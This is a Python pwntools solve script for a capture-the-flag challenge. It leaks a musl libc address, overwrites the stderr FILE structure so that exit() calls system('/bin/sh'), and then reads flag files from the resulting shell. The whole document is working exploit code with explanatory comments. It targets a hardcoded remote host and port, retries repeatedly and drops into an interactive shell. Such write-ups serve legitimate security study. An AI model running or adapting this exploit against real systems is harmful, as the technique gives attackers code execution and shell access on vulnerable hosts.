#!/usr/bin/env python3
# CTF pwn solve: musl FILE-structure exit exploit
#
# Vulnerability (in main):
#   - printf("%p", puts)         -> leaks resolved address of puts  (musl libc leak)
#   - fgets(buf, 0xff, stdin)    -> reads up to 0xfe attacker bytes
#   - memcpy(stderr, buf, 0x100) -> OVERWRITES the stderr FILE struct with our bytes
#
# On program exit, musl's exit() -> __stdio_exit() -> close_file(stderr):
#     if (f->lock >= 0) __lockfile(f);          # offset 0x8c -> set negative to skip
#     if (f->wpos != f->wbase) f->write(f,0,0); # 0x28 != 0x38 -> call [f+0x48] with rdi=f
#     if (f->rpos != f->rend)  f->seek(...)     # 0x08 == 0x10 -> skip
# We set write = system and put "/bin/sh" at offset 0 (= rdi = f) -> system("/bin/sh").
#
# Run against the live target:
#     python3 solve_musl_file.py remote 136.71.32.116 6028
# Local test (run from the dir containing ./chall and ./libc.so):
#     python3 solve_musl_file.py local

import sys
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

# Offsets in the provided musl libc.so (1.2.5-git)
PUTS_OFF   = 0x570cd
SYSTEM_OFF = 0x4955a

def build(system_addr):
    p  = b"/bin/sh\x00"          # 0x00 flags  -> rdi points here = "/bin/sh"
    p += p64(0)                  # 0x08 rpos
    p += p64(0)                  # 0x10 rend   (== rpos -> skip seek)
    p += p64(0)                  # 0x18 close
    p += p64(0)                  # 0x20 wend
    p += p64(1)                  # 0x28 wpos   (!= wbase -> trigger write)
    p += p64(0)                  # 0x30 mustbezero_1
    p += p64(0)                  # 0x38 wbase
    p += p64(0)                  # 0x40 read
    p += p64(system_addr)        # 0x48 write  = system
    p += p64(0)                  # 0x50 seek
    p += p64(0)                  # 0x58 buf
    p += p64(0)                  # 0x60 buf_size
    p += p64(0)                  # 0x68 prev
    p += p64(0)                  # 0x70 next
    p += p64(0)                  # 0x78 fd / pipe_pid
    p += p64(0)                  # 0x80 lockcount
    p += p64(0xffffffff00000000) # 0x88 mode=0 , lock=0xffffffff (negative -> skip lock)
    assert len(p) == 0x90, hex(len(p))
    return p

def attempt(io, oneshot=True):
    io.recvuntil(b"0x")
    leak = int(io.recvn(12), 16)          # "%p" has no trailing newline; 48-bit addr = 12 hex digits
    base = leak - PUTS_OFF
    system = base + SYSTEM_OFF
    log.info("puts   = %#x", leak)
    log.info("base   = %#x", base)
    log.info("system = %#x", system)
    if base & 0xfff:
        log.warning("base not page-aligned -> leak parse error; retry")
        return False
    payload = build(system)
    if b"\n" in payload:                  # 0x0a would truncate fgets -> fresh ASLR fixes it
        log.warning("payload contains 0x0a (newline) -> reconnect & retry")
        return False
    io.sendline(payload)                  # payload + \n; fgets stops, shell takes over stdin
    if oneshot:
        io.sendline(b"echo ===PWNED===; id; cat flag* 2>/dev/null; cat /flag* 2>/dev/null; "
                    b"cat /home/*/flag* 2>/dev/null; ls -la")
        io.sendline(b"echo ===END===")
        try:
            out = io.recvuntil(b"===END===", timeout=6)
            print("\n==== SHELL OUTPUT ====\n" + out.decode(errors="replace"))
            return True
        except EOFError:
            return False
    return True

def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "remote"
    if mode == "local":
        io = process("./chall")
        attempt(io, oneshot=True)
        io.interactive()
        return
    host = sys.argv[2] if len(sys.argv) > 2 else "136.71.32.116"
    port = int(sys.argv[3]) if len(sys.argv) > 3 else 6028
    for i in range(30):
        log.info("=== attempt %d ===", i + 1)
        try:
            io = remote(host, port)
        except Exception as e:
            log.warning("connect failed: %r", e); continue
        try:
            if attempt(io, oneshot=False):
                log.success("payload sent; dropping to interactive shell")
                io.sendline(b"id; echo ===; cat flag* /flag* /home/*/flag* 2>/dev/null; ls -la")
                io.interactive()
                return
        except Exception as e:
            log.warning("attempt error: %r", e)
        io.close()
    log.failure("exhausted attempts")

if __name__ == "__main__":
    main()
